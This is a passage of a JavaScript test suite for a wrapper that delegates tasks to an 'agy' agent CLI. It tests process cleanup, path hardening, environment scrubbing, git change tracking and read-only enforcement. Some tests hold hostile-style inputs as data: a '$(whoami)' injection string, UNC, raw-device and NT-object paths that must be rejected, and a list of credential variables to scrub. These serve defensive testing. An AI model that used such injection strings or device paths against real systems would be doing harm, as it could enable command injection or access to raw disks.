    const childStillAlive = isPidAlive(childPid);
    const grandchildStillAlive = isPidAlive(grandchildPid);
    // Defensive cleanup if assertion is about to fail
    if (!bothDead) {
      try { process.kill(grandchildPid, 'SIGKILL'); } catch {}
      try { process.kill(childPid, 'SIGKILL'); } catch {}
    }
    assert.equal(bothDead, true, `Leaked process(es): child(${childPid})=${childStillAlive}, grandchild(${grandchildPid})=${grandchildStillAlive}`);
  });
});

test('10b. Direct killProcessTree terminates child and grandchild with zero leaks and CANCELED maps to exit 130', async () => {
  const canceledOutcome = classifyOutcome({ canceled: true });
  assert.equal(canceledOutcome.exitCode, EXIT.CANCELED);
  assert.equal(canceledOutcome.status, 'CANCELED');

  await withTempDir(async (dir) => {
    const grandchildPidFile = path.join(dir, 'direct-grandchild.pid');
    const spawnerScript = `
      const { spawn } = require('node:child_process');
      const fs = require('node:fs');
      const gc = spawn(process.execPath, ['-e', 'setInterval(() => {}, 1000);'], { stdio: 'ignore', windowsHide: true });
      fs.writeFileSync(${JSON.stringify(grandchildPidFile)}, String(gc.pid), 'utf8');
      setInterval(() => {}, 1000);
    `;
    const child = spawn(process.execPath, ['-e', spawnerScript], {
      stdio: 'ignore',
      windowsHide: true,
      detached: process.platform !== 'win32',
    });

    let grandchildPid = null;
    try {
      const ready = await waitForCondition(() => {
        if (!fs.existsSync(grandchildPidFile)) return false;
        try {
          return /^\d+$/.test(fs.readFileSync(grandchildPidFile, 'utf8').trim());
        } catch {
          return false;
        }
      }, 5000);
      assert.equal(ready, true, 'Grandchild PID file with valid integer PID was not written in time');
      grandchildPid = Number(fs.readFileSync(grandchildPidFile, 'utf8').trim());
      assert.equal(isPidAlive(child.pid), true, 'Child should be alive before killProcessTree');
      assert.equal(isPidAlive(grandchildPid), true, 'Grandchild should be alive before killProcessTree');

      await killProcessTree(child);

      const bothDead = await waitForCondition(() => !isPidAlive(child.pid) && !isPidAlive(grandchildPid), 5000);
      const childStillAlive = isPidAlive(child.pid);
      const grandchildStillAlive = isPidAlive(grandchildPid);
      assert.equal(bothDead, true, `killProcessTree leaked process(es): child(${child.pid})=${childStillAlive}, grandchild(${grandchildPid})=${grandchildStillAlive}`);
    } finally {
      if (grandchildPid && isPidAlive(grandchildPid)) {
        try { process.kill(grandchildPid, 'SIGKILL'); } catch {}
      }
      if (child.pid && isPidAlive(child.pid)) {
        try { process.kill(child.pid, 'SIGKILL'); } catch {}
      }
    }
  });
});

// ---------------------------------------------------------------------------
// 11. Windows paths with spaces & UNC / device / NT-object / broad-grant rejection
// ---------------------------------------------------------------------------
test('11a. Repository path containing spaces works end-to-end', async () => {
  await withTempDir(async (dir) => {
    const spacedRepo = path.join(dir, 'my test repo');
    fs.mkdirSync(spacedRepo, { recursive: true });
    const promptPath = writePromptFile(spacedRepo, 'Work inside spaced path.');
    const recordFile = path.join(dir, 'spaced-record.json');

    const res = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', spacedRepo, '--no-git-diff'],
      { env: { FAKE_AGY_RECORD_FILE: recordFile } },
    );

    assert.equal(res.code, EXIT.SUCCESS);
    assert.equal(res.json?.ok, true);
    const rec = JSON.parse(fs.readFileSync(recordFile, 'utf8'));
    const addDirIdx = rec.argv.indexOf('--add-dir');
    assert.notEqual(addDirIdx, -1);
    assert.equal(path.resolve(rec.argv[addDirIdx + 1]).toLowerCase(), path.resolve(spacedRepo).toLowerCase());
  });
});

test('11b. --add-dir rejects UNC, device, NT-object, root, and home directory before spawning agy', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Attempt unsafe --add-dir.');
    const rootDrive = process.platform === 'win32' ? 'C:\\' : '/';
    const unsafePaths = [
      '\\\\server\\share',
      '//server/share',
      '\\\\.\\PhysicalDrive0',
      '\\??\\C:\\Windows',
      rootDrive,
      os.homedir(),
    ];

    for (let i = 0; i < unsafePaths.length; i += 1) {
      const marker = path.join(dir, `unsafe-dir-${i}.log`);
      const res = await runWrapperAsync(
        ['run', '--prompt-file', promptPath, '--cwd', dir, '--add-dir', unsafePaths[i], '--no-git-diff'],
        { env: { FAKE_AGY_SPAWN_MARKER: marker } },
      );
      assert.equal(res.code, EXIT.USAGE_ERROR, `Expected exit 1 for unsafe --add-dir: ${unsafePaths[i]}`);
      assert.equal(res.json?.status, 'USAGE_ERROR');
      assert.equal(fs.existsSync(marker), false, `fake-agy must never be spawned for unsafe --add-dir: ${unsafePaths[i]}`);
    }
  });
});

// ---------------------------------------------------------------------------
// 12. Long & special-character prompts (250 KB) + NUL byte rejection
// ---------------------------------------------------------------------------
test('12a. 250 KB special-character prompt with BOM, quotes, shell metacharacters, CRLF, and Unicode arrives intact', async () => {
  await withTempDir(async (dir) => {
    const specialLine = 'Line with "double", \'single\', `backticks`, $(whoami), %PATH%, &|;<>! café 🚀 日本語\r\n';
    const repeatCount = Math.ceil((256 * 1024) / Buffer.byteLength(specialLine, 'utf8'));
    const expectedBody = specialLine.repeat(repeatCount);
    assert.ok(Buffer.byteLength(expectedBody, 'utf8') >= 250 * 1024, 'Prompt must be >= 250 KB');

    const promptPath = path.join(dir, 'special-250kb.md');
    fs.writeFileSync(promptPath, `\uFEFF${expectedBody}`, 'utf8');

    const expectedSha = crypto.createHash('sha256').update(expectedBody, 'utf8').digest('hex');
    const expectedBytes = Buffer.byteLength(expectedBody, 'utf8');

    const res = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { FAKE_AGY_SCENARIO: 'echo_prompt_hash' } },
    );

    assert.equal(res.code, EXIT.SUCCESS);
    assert.equal(res.json?.ok, true);
    assert.equal(res.json?.structured_output?.hasBom, false);
    assert.equal(res.json?.structured_output?.byteLength, expectedBytes);
    assert.equal(res.json?.structured_output?.sha256, expectedSha);
  });
});

test('12b. Prompt containing NUL (\\0) byte is rejected with exit 1 before spawning agy', async () => {
  await withTempDir(async (dir) => {
    const promptPath = path.join(dir, 'nul-prompt.md');
    fs.writeFileSync(promptPath, 'hello\0world', 'utf8');
    const marker = path.join(dir, 'nul-marker.log');

    const res = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { FAKE_AGY_SPAWN_MARKER: marker } },
    );

    assert.equal(res.code, EXIT.USAGE_ERROR);
    assert.equal(res.json?.status, 'USAGE_ERROR');
    assert.equal(fs.existsSync(marker), false);
  });
});

// ---------------------------------------------------------------------------
// 13. Environment hygiene
// ---------------------------------------------------------------------------
test('13. Delegated auth/API env vars are scrubbed and MSYS2_ARG_CONV_EXCL is set to *', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Inspect child env.');
    const expectedKeys = [
      'GEMINI_API_KEY',
      'GOOGLE_API_KEY',
      'GOOGLE_GEMINI_BASE_URL',
      'GOOGLE_APPLICATION_CREDENTIALS',
      'GOOGLE_GENAI_USE_VERTEXAI',
      'AGY_ADC_AUTH',
      'GOOGLE_GENAI_USE_ENTERPRISE',
      'ANTIGRAVITY_PROJECT_ID',
      'ANTHROPIC_API_KEY',
      'ANTHROPIC_AUTH_TOKEN',
      'CLAUDE_CODE_OAUTH_TOKEN',
    ];
    const injected = {};
    for (const k of expectedKeys) injected[k] = `secret-${k}`;

    const res = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { ...injected, FAKE_AGY_SCENARIO: 'inspect_env' } },
    );

    assert.equal(res.code, EXIT.SUCCESS);
    assert.deepEqual(res.json?.structured_output?.presentScrubbed, []);
    assert.equal(res.json?.structured_output?.msys2ArgConvExcl, '*');
  });
});

// ---------------------------------------------------------------------------
// 14. Git workspace verification & --read-only
// ---------------------------------------------------------------------------
test('14a. Git workspace verification detects modified/added files and handles pre-existing dirty files accurately', async () => {
  await withTempDir(async (dir) => {
    const repoDir = path.join(dir, 'repo');
    fs.mkdirSync(repoDir, { recursive: true });
    initGitRepo(repoDir, {
      'a.txt': 'original a\n',
      'dirty.txt': 'original dirty\n',
    });

    const promptPath = writePromptFile(dir, 'Edit workspace files.');

    // Make dirty.txt dirty BEFORE delegation
    fs.writeFileSync(path.join(repoDir, 'dirty.txt'), 'pre-existing user edit\n', 'utf8');

    // Run 1: modify a.txt, add b.txt, leave dirty.txt untouched
    const mut1 = JSON.stringify([
      { op: 'write', path: 'a.txt', content: 'modified by agy\n' },
      { op: 'write', path: 'b.txt', content: 'created by agy\n' },
    ]);
    const res1 = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', repoDir],
      { env: { FAKE_AGY_MUTATE_JSON: mut1 } },
    );

    assert.equal(res1.code, EXIT.SUCCESS);
    assert.deepEqual(res1.json?.changed_files, {
      is_git_repo: true,
      added: ['b.txt'],
      modified: ['a.txt'],
      deleted: [],
      head_changed: false,
      unexpected_in_readonly: false,
    });

    // Run 2: modify already-dirty dirty.txt further -> MUST be detected via content hash
    const mut2 = JSON.stringify([
      { op: 'append', path: 'dirty.txt', content: 'additional edit by agy\n' },
    ]);
    const res2 = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', repoDir],
      { env: { FAKE_AGY_MUTATE_JSON: mut2 } },
    );

    assert.equal(res2.code, EXIT.SUCCESS);
    assert.deepEqual(res2.json?.changed_files, {
      is_git_repo: true,
      added: [],
      modified: ['dirty.txt'],
      deleted: [],
      head_changed: false,
      unexpected_in_readonly: false,
    });
  });
});

test('14b. --read-only passes --mode plan + --settings lock (not --mode auto) and flags unexpected edits', async () => {
  await withTempDir(async (dir) => {
    const repoDir = path.join(dir, 'ro-repo');
    fs.mkdirSync(repoDir, { recursive: true });
    initGitRepo(repoDir, { 'a.txt': 'clean\n' });

    const promptPath = writePromptFile(dir, 'Read-only code review.');
    const recordFile = path.join(dir, 'ro-record.json');
    const mut = JSON.stringify([{ op: 'write', path: 'a.txt', content: 'unexpected write!\n' }]);

    const res = await runWrapperAsync(
      ['run', '--read-only', '--prompt-file', promptPath, '--cwd', repoDir],
      {
        env: {
          FAKE_AGY_RECORD_FILE: recordFile,
          FAKE_AGY_MUTATE_JSON: mut,
        },
      },
    );

    assert.equal(res.code, EXIT.SUCCESS);
    assert.equal(res.json?.mode, 'read-only');

    const rec = JSON.parse(fs.readFileSync(recordFile, 'utf8'));
    const modeIdx = rec.argv.indexOf('--mode');
    assert.notEqual(modeIdx, -1);
    assert.equal(rec.argv[modeIdx + 1], 'plan');
    assert.ok(!rec.argv.includes('auto'), '--read-only must not pass --mode auto');

    const settingsIdx = rec.argv.indexOf('--settings');
    assert.notEqual(settingsIdx, -1);
    assert.equal(rec.argv[settingsIdx + 1], READ_ONLY_SETTINGS);
    assert.ok(rec.argv.includes('--disable-slash-commands'), '--read-only must pass --disable-slash-commands by default');

    assert.equal(res.json?.changed_files?.is_git_repo, true);
    assert.deepEqual(res.json?.changed_files?.modified, ['a.txt']);
    assert.equal(res.json?.changed_files?.unexpected_in_readonly, true);
    assert.ok(
      (res.json?.warnings ?? []).some((w) => /unexpected.*read-only/i.test(w)),
      'Expected read-only mutation warning',
    );
  });
});

// ---------------------------------------------------------------------------
// 15. models and doctor subcommands
// ---------------------------------------------------------------------------
test('15a. models parses slug+display and display-only CRLF lines while skipping header', async () => {
  const modelsOutput = [
    'Fetching available models...',
    'gemini-3-pro  Gemini 3 Pro',
    'claude-sonnet-4-6\tClaude Sonnet 4.6',
    'Gemini 3 Flash Preview',
  ].join('\r\n') + '\r\n';

  const res = await runWrapperAsync(['models'], {
    env: { FAKE_AGY_MODELS_STDOUT: modelsOutput },
  });

  assert.equal(res.code, EXIT.SUCCESS);
  assert.equal(res.json?.ok, true);
  assert.equal(res.json?.status, 'SUCCESS');
  assert.deepEqual(res.json?.models, [
    { slug: 'gemini-3-pro', name: 'Gemini 3 Pro' },
    { slug: 'claude-sonnet-4-6', name: 'Claude Sonnet 4.6' },
    { slug: null, name: 'Gemini 3 Flash Preview' },
  ]);
});

test('15b. doctor returns structured JSON verifying version, Auto support, help flags, /config, models, and scrubbed ambient env', async () => {
  const res = await runWrapperAsync(['doctor'], {
    env: {
      GEMINI_API_KEY: 'ambient-key-1',
      GOOGLE_API_KEY: 'ambient-key-2',
    },
  });

  assert.equal(res.code, EXIT.SUCCESS);
  assert.equal(res.json?.ok, true);
  assert.equal(res.json?.status, 'SUCCESS');
  assert.equal(res.json?.version, '1.5.16');
  assert.equal(res.json?.auto_support?.supported, true);
  assert.equal(res.json?.help_flags?.ok, true);
  assert.deepEqual(res.json?.help_flags?.missing, []);
  assert.equal(res.json?.config_check?.ok, true);
  assert.equal(res.json?.config_check?.host_sandbox_denied, false);
  assert.equal(res.json?.models_check?.ok, true);
  assert.equal(res.json?.models_check?.count, 3);
  assert.ok(res.json?.ambient_env_vars_scrubbed?.includes('GEMINI_API_KEY'));
  assert.ok(res.json?.ambient_env_vars_scrubbed?.includes('GOOGLE_API_KEY'));
});

test('doctor --support exposes only shareable checks, including on failure', async () => {
  for (const denied of [false, true]) {
    const env = denied ? { FAKE_AGY_CONFIG_SANDBOX_DENIED: '1' } : {};
    const result = await runWrapperAsync(['doctor', '--support'], { env });
    assert.equal(result.code, denied ? EXIT.AGY_FAILED : EXIT.SUCCESS);
    assert.equal(result.json.support_report, true);
    assert.equal(result.json.config_ok, !denied);
    assert.deepEqual(Object.keys(result.json).sort(), [
      'support_report', 'ok', 'status', 'exit_code', 'plugin_version', 'node_version',
      'platform', 'agy_version', 'is_wsl', 'git_available', 'help_flags_ok',
      'platform_auto_supported', 'account_auto_available', 'config_ok', 'models_ok',
    ].sort());
  }
});

test('quota recognizes camel-case percentage buckets and exhaustion on stderr', async () => {
  const pct = JSON.stringify({ buckets: [{ remainingPct: 0 }] });
  const result = await runWrapperAsync(['quota'], { env: {
    FAKE_AGY_USAGE_STDOUT: pct, FAKE_AGY_QUOTA_STDOUT: pct,
  } });
  assert.equal(result.code, EXIT.QUOTA_EXHAUSTED);
  const env = {};
  for (const name of ['USAGE', 'QUOTA', 'CREDITS']) {
    env[`FAKE_AGY_${name}_EXIT`] = '1';
    env[`FAKE_AGY_${name}_STDERR`] = 'RESOURCE_EXHAUSTED';
  }
  assert.equal((await runWrapperAsync(['quota'], { env })).code, EXIT.QUOTA_EXHAUSTED);
});

test('journal preserves an active lock and resumes through a workspace alias', async () => {
  await withTempDir(async (dir) => {
    const real = path.join(dir, 'workspace');
    const alias = path.join(dir, 'alias');
    fs.mkdirSync(real);
    fs.symlinkSync(real, alias, process.platform === 'win32' ? 'junction' : 'dir');
    const lock = path.join(dir, 'runs.jsonl.lock');
    fs.writeFileSync(lock, String(process.pid));
    fs.utimesSync(lock, new Date(0), new Date(0));
    const run = { run_id: 'alias-test', cwd: alias, conversation_id: 'same-conversation' };
    assert.throws(() => appendRunEntry(dir, run), /journal lock/);
    assert.equal(fs.existsSync(path.join(dir, 'runs.jsonl')), false);
    assert.equal(fs.readFileSync(lock, 'utf8'), String(process.pid));
    fs.unlinkSync(lock);
    appendRunEntry(dir, run);
    assert.equal(findLastRun(dir, real)?.conversation_id, run.conversation_id);
    assert.equal(findLastRun(dir, alias)?.conversation_id, run.conversation_id);
  });
});

test('15c. doctor detects host sandbox Access is denied on .gemini/antigravity-cli', async () => {
  const res = await runWrapperAsync(['doctor'], {
    env: { FAKE_AGY_CONFIG_SANDBOX_DENIED: '1' },
  });

  assert.equal(res.code, EXIT.AGY_FAILED);
  assert.equal(res.json?.ok, false);
  assert.equal(res.json?.exit_code, EXIT.AGY_FAILED);
  assert.equal(res.json?.config_check?.host_sandbox_denied, true);
  assert.match(res.json?.error ?? '', /HOST_SANDBOX_DENIED/);
});

// ---------------------------------------------------------------------------
// 16. Remediation regression suite (Security, Streaming, CLI, Git, Doctor)
// ---------------------------------------------------------------------------
test('16a. Mixed-slash UNC, Windows DOS device names, and homeDir ancestor rejected across path flags', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Path hardening test.');
    const homeParent = path.dirname(os.homedir());

    // Mixed-slash UNC across --add-dir, --prompt-file, --json-schema, --output-file
    const cliCases = [
      ['--prompt-file', promptPath, '--cwd', dir, '--add-dir', homeParent],
    ];
    if (process.platform === 'win32') {
      cliCases.unshift(
        ['--prompt-file', promptPath, '--cwd', dir, '--add-dir', '\\/server/share'],
        ['--prompt-file', promptPath, '--cwd', dir, '--add-dir', '/\\server\\share'],
        ['--prompt-file', '\\/server/share/prompt.md', '--cwd', dir],
        ['--prompt-file', promptPath, '--cwd', dir, '--json-schema', '\\/server/share/schema.json'],
        ['--prompt-file', promptPath, '--cwd', dir, '--output-file', '\\/server/share/out.json'],
      );
      cliCases.push(
        ['--prompt-file', 'CON', '--cwd', dir],
        ['--prompt-file', promptPath, '--cwd', dir, '--output-file', path.join(dir, 'CON.json')],
        ['--prompt-file', promptPath, '--cwd', dir, '--json-schema', 'NUL'],
      );
    } else {
      cliCases.push(
        ['--prompt-file', promptPath, '--cwd', dir, '--add-dir', '/'],
        ['--prompt-file', promptPath, '--cwd', dir, '--add-dir', os.homedir()],
      );
    }

    for (let i = 0; i < cliCases.length; i += 1) {
      const marker = path.join(dir, `path-hardening-${i}.log`);
      const res = await runWrapperAsync(['run', '--no-git-diff', ...cliCases[i]], {
        env: { FAKE_AGY_SPAWN_MARKER: marker },
      });
      assert.equal(res.code, EXIT.USAGE_ERROR, `Expected exit 1 for ${cliCases[i].join(' ')}`);
      assert.equal(res.json?.status, 'USAGE_ERROR');
      assert.equal(fs.existsSync(marker), false);
    }

    // Unit-level Windows DOS device check regardless of host OS
    assert.throws(() => validateFilePath('CON', '--output-file', { platform: 'win32' }), /DOS device/i);
    assert.throws(() => validateFilePath('C:\\tmp\\com1.txt', '--prompt-file', { platform: 'win32' }), /DOS device/i);
    assert.throws(() => validateFilePath('\\/server/share/a.json', '--json-schema', { platform: 'win32' }), /unsafe/i);
  });
});

test('15b. AGY_TEST_* overrides require CLAUDE_AGY_TEST_ISOLATED, not just AGY_BIN', () => {
  const envWithBin = {
    AGY_BIN: FAKE_AGY,
    AGY_TEST_PLATFORM: 'linux',
    AGY_TEST_OS_RELEASE: '5.15.153.1-microsoft-standard-WSL2',
  };
  const withoutIsolation = getWslInfo({ platform: 'win32', env: envWithBin });
  assert.equal(withoutIsolation.isWsl, false, 'AGY_BIN alone must not honor AGY_TEST_PLATFORM');
  const withIsolation = getWslInfo({ env: { ...envWithBin, CLAUDE_AGY_TEST_ISOLATED: '1' } });
  assert.equal(withIsolation.isWsl, true, 'CLAUDE_AGY_TEST_ISOLATED must enable the test override');
});

test('16b. AGY_BIN UNC/directory rejection, PATH scan without CWD hijack, .cmd shim refusal, and WSL interop message', async () => {  await withTempDir(async (dir) => {
    // AGY_BIN pointing to UNC or directory must fail
    assert.throws(() => resolveAgyBinary({ platform: 'win32', env: { AGY_BIN: '\\\\server\\share\\agy.exe' } }), /unsafe/i);
    assert.throws(() => resolveAgyBinary({ platform: 'win32', env: { AGY_BIN: ' \\\\server\\share\\agy.exe' } }), /unsafe/i);
    assert.throws(() => resolveAgyBinary({ platform: 'win32', env: { AGY_BIN: '\\/server/share/agy.exe' } }), /unsafe/i);
    assert.throws(() => resolveAgyBinary({ platform: 'win32', env: { AGY_BIN: dir } }), /not a file/i);

    // Windows PATH scanning: skip '.' and relative dirs, find agy.exe in absolute dir
    if (process.platform === 'win32') {
      const binDir = path.join(dir, 'bin');
      const shimDir = path.join(dir, 'shim-only');
      fs.mkdirSync(binDir, { recursive: true });
      fs.mkdirSync(shimDir, { recursive: true });
      const fakeExe = path.join(binDir, 'agy.exe');
      const fakeCmd = path.join(shimDir, 'agy.cmd');
      fs.writeFileSync(fakeExe, 'MZ', 'utf8');
      fs.writeFileSync(fakeCmd, '@echo off\r\n', 'utf8');

      // Only '.' and relative path in PATH -> must NOT resolve even if cwd had agy.exe
      assert.throws(
        () => resolveAgyBinary({
          platform: 'win32',
          env: { PATH: `.;relative-dir;\\\\unc\\share`, LOCALAPPDATA: path.join(dir, 'none'), USERPROFILE: path.join(dir, 'none') },
        }),
        /not found/i,
      );

      // Absolute PATH entry containing agy.exe -> resolves
      const resolvedWin = resolveAgyBinary({
        platform: 'win32',
        env: { PATH: `.;${binDir}`, LOCALAPPDATA: path.join(dir, 'none'), USERPROFILE: path.join(dir, 'none') },
      });
      assert.equal(resolvedWin.command, fakeExe);

      // Only agy.cmd on PATH -> refused with explicit security message
      assert.throws(
        () => resolveAgyBinary({
          platform: 'win32',
          env: { PATH: shimDir, LOCALAPPDATA: path.join(dir, 'none'), USERPROFILE: path.join(dir, 'none') },
        }),
        /\.cmd\/\.bat shims are refused/i,
      );
    }

    // WSL interop diagnostic when native Linux agy is missing but /mnt/c/.../agy.exe exists
    const fakeFsFiles = new Set(['/mnt/c/Users/test/AppData/Local/agy/bin/agy.exe']);
    assert.throws(
      () => resolveAgyBinary({
        platform: 'linux',
        release: '5.15.153.1-microsoft-standard-WSL2',
        homeDir: '/home/user',
        env: {
          WSL_DISTRO_NAME: 'Ubuntu',
          PATH: '.:/usr/bin:/mnt/c/Users/test/AppData/Local/agy/bin',
        },
        statSync: (p) => {
          if (fakeFsFiles.has(p)) return { isFile: () => true };
          throw Object.assign(new Error('ENOENT'), { code: 'ENOENT' });
        },
        accessSync: () => {},
      }),
      /Install native Linux agy inside WSL/i,
    );
  });
});

test('16c. Non-object NDJSON lines, missing trailing newline, structured-only output, and whitespace-only response', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Stream edge cases.');

    const r1 = await runWrapperAsync(['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'], {
      env: { FAKE_AGY_SCENARIO: 'non_object_and_no_trailing_nl' },
    });
    assert.equal(r1.code, EXIT.SUCCESS, `r1 failed: ${JSON.stringify(r1.json)} stderr=${r1.stderr}`);
    assert.equal(r1.json?.ok, true);
    assert.equal(r1.json?.response, 'Parsed final line without trailing newline.');

    const r2 = await runWrapperAsync(['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'], {
      env: { FAKE_AGY_SCENARIO: 'structured_only_empty_response' },
    });
    assert.equal(r2.code, EXIT.SUCCESS);
    assert.equal(r2.json?.ok, true);
    assert.equal(r2.json?.response, null);
    assert.deepEqual(r2.json?.structured_output, { answer: 42, ok: true });

    const r3 = await runWrapperAsync(['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'], {
      env: { FAKE_AGY_SCENARIO: 'whitespace_only_response' },
    });
    assert.equal(r3.code, EXIT.EMPTY_RESPONSE);
    assert.equal(r3.json?.status, 'EMPTY_RESPONSE');
    assert.equal(r3.json?.response, null);
  });
});

test('16d. CLI_FLAG_ERROR does not override a SUCCESS turn when tool stderr mentions unknown flag', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Run tool with noisy stderr.');
    const res = await runWrapperAsync(['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'], {
      env: { FAKE_AGY_SCENARIO: 'success_with_unknown_flag_stderr' },
    });
    assert.equal(res.code, EXIT.SUCCESS);
    assert.equal(res.json?.ok, true);
    assert.equal(res.json?.status, 'SUCCESS');
    assert.match(res.json?.response ?? '', /completed cleanly/i);
  });
});

test('16e. Post-SUCCESS exit hang is rescued by salvageTimer without stallTimer or softDenied overriding it', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Emit result then hang.');
    const res = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', '--stall-timeout', '1'],
      {
        env: {
          FAKE_AGY_SCENARIO: 'post_result_hang_salvage',
          AGY_TEST_SALVAGE_MS: '400',
        },
      },
    );
    assert.equal(res.code, EXIT.SUCCESS);
    assert.equal(res.json?.ok, true);
    assert.equal(res.json?.status, 'SUCCESS');
    assert.equal(res.json?.response, 'Completed before exit hang.');
    assert.ok(
      (res.json?.warnings ?? []).some((w) => /Salvaged SUCCESS result/i.test(w)),
      'Expected salvage warning in envelope.warnings',
    );
  });
});

test('16f. init event reporting mode: "default" triggers AUTO_UNAVAILABLE (exit 17) promptly', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Verify init mode enforcement.');
    const res = await runWrapperAsync(['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'], {
      env: { FAKE_AGY_SCENARIO: 'init_default_mode' },
    });
    assert.equal(res.code, EXIT.AUTO_UNAVAILABLE);
    assert.equal(res.json?.status, 'AUTO_UNAVAILABLE');
    assert.match(res.json?.error ?? '', /reported mode "default"/i);
    assert.ok(res.durationMs < 8000, `Expected prompt kill (<8s), took ${res.durationMs}ms`);
  });
});

test('16f2. Auto fallback before init never receives the task, even when a tool event follows', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Do not run this task.');
    const record = path.join(dir, 'fallback-record.json');
    const res = await runWrapperAsync(['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'], {
      env: { FAKE_AGY_SCENARIO: 'auto_fallback_then_tool', FAKE_AGY_RECORD_FILE: record },
    });
    assert.equal(res.code, EXIT.AUTO_UNAVAILABLE);
    assert.equal(res.json?.status, 'AUTO_UNAVAILABLE');
    assert.equal(res.json?.prompt_dispatched, false, 'the task must not be sent before Auto is confirmed');
    assert.deepEqual(res.json?.actions_before_kill, { prompt_dispatched: false, tool_events: 0 });
    assert.ok(res.durationMs < 8000, `Expected prompt kill (<8s), took ${res.durationMs}ms`);
    const recorded = JSON.parse(fs.readFileSync(record, 'utf8'));
    assert.equal(recorded.promptReceived, false);
    assert.equal(recorded.promptLength, 0);
  });
});

test('16f3. A fallback or mode change after the prompt still kills and reports prior tool events', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Run a task that changes mode mid-stream.');
    for (const scenario of ['auto_fallback_after_prompt', 'mode_change_after_prompt']) {
      const res = await runWrapperAsync(['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'], {
        env: { FAKE_AGY_SCENARIO: scenario },
      });
      assert.equal(res.code, EXIT.AUTO_UNAVAILABLE, `${scenario} must fail closed`);
      assert.equal(res.json?.status, 'AUTO_UNAVAILABLE');
      assert.equal(res.json?.prompt_dispatched, true, `${scenario} had already dispatched the task`);
      assert.deepEqual(res.json?.actions_before_kill, { prompt_dispatched: true, tool_events: 1 }, `${scenario} must report the tool event`);
      assert.ok(res.durationMs < 8000, `${scenario} took ${res.durationMs}ms`);
    }
  });
});

test('16g. Malformed CLI args (--model --read-only, empty --stall-timeout/--json-schema, extra args to models/doctor) exit 1', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Bad CLI args.');
    const badInvocations = [
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--model', '--read-only'],
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--stall-timeout', ''],
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--stall-timeout', '999999'],
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--timeout', '0'],
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--timeout', '90000'],
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--json-schema', ''],
      ['models', '--extra'],
      ['doctor', 'unexpected-arg'],
    ];

    for (const args of badInvocations) {
      const res = await runWrapperAsync(args);
      assert.equal(res.code, EXIT.USAGE_ERROR, `Expected exit 1 for: ${args.join(' ')}`);
      assert.equal(res.json?.status, 'USAGE_ERROR');
      assert.equal(res.json?.exit_code, EXIT.USAGE_ERROR);
    }
  });
});

test('16h. Git verification tracks renames (git mv), deletions, untracked-dir mutations (-uall), and HEAD commits in --read-only', async () => {
  await withTempDir(async (dir) => {
    const repoDir = path.join(dir, 'git-edge-repo');
    fs.mkdirSync(repoDir, { recursive: true });
    initGitRepo(repoDir, {
      'old.txt': 'rename me\n',
      'drop.txt': 'delete me\n',
    });
    // Create a pre-existing untracked directory with a file
    const untrackedDir = path.join(repoDir, 'untracked-dir');
    fs.mkdirSync(untrackedDir, { recursive: true });
    fs.writeFileSync(path.join(untrackedDir, 'existing.txt'), 'before\n', 'utf8');

    const promptPath = writePromptFile(dir, 'Perform complex git mutations.');

    // Run 1: git mv, delete, and add a file inside pre-existing untracked directory
    const mut1 = JSON.stringify([
      { op: 'git', args: ['mv', 'old.txt', 'renamed.txt'] },
      { op: 'delete', path: 'drop.txt' },
      { op: 'write', path: 'untracked-dir/new-inside.txt', content: 'added inside untracked dir\n' },
    ]);
    const r1 = await runWrapperAsync(['run', '--prompt-file', promptPath, '--cwd', repoDir], {
      env: { FAKE_AGY_MUTATE_JSON: mut1 },
    });
    assert.equal(r1.code, EXIT.SUCCESS, `r1 failed: ${JSON.stringify(r1.json)} stderr=${r1.stderr}`);
    assert.equal(r1.json?.changed_files?.is_git_repo, true);
    assert.deepEqual(r1.json?.changed_files?.added, ['renamed.txt', 'untracked-dir/new-inside.txt']);
    assert.deepEqual(r1.json?.changed_files?.deleted, ['drop.txt', 'old.txt']);
    assert.equal(r1.json?.changed_files?.head_changed, false);

    // Run 2: git commit inside --read-only (working tree stays clean, HEAD moves!)
    runGit(repoDir, ['add', '-A']);
    runGit(repoDir, ['commit', '-m', 'reset baseline']);
    const mut2 = JSON.stringify([
      { op: 'write', path: 'committed.txt', content: 'sneaky commit\n' },
      { op: 'git', args: ['add', 'committed.txt'] },
      { op: 'git', args: ['commit', '-m', 'sneaky commit during readonly'] },
    ]);
    const r2 = await runWrapperAsync(['run', '--read-only', '--prompt-file', promptPath, '--cwd', repoDir], {
      env: { FAKE_AGY_MUTATE_JSON: mut2 },
    });
    assert.equal(r2.code, EXIT.SUCCESS);
    assert.equal(r2.json?.changed_files?.head_changed, true);
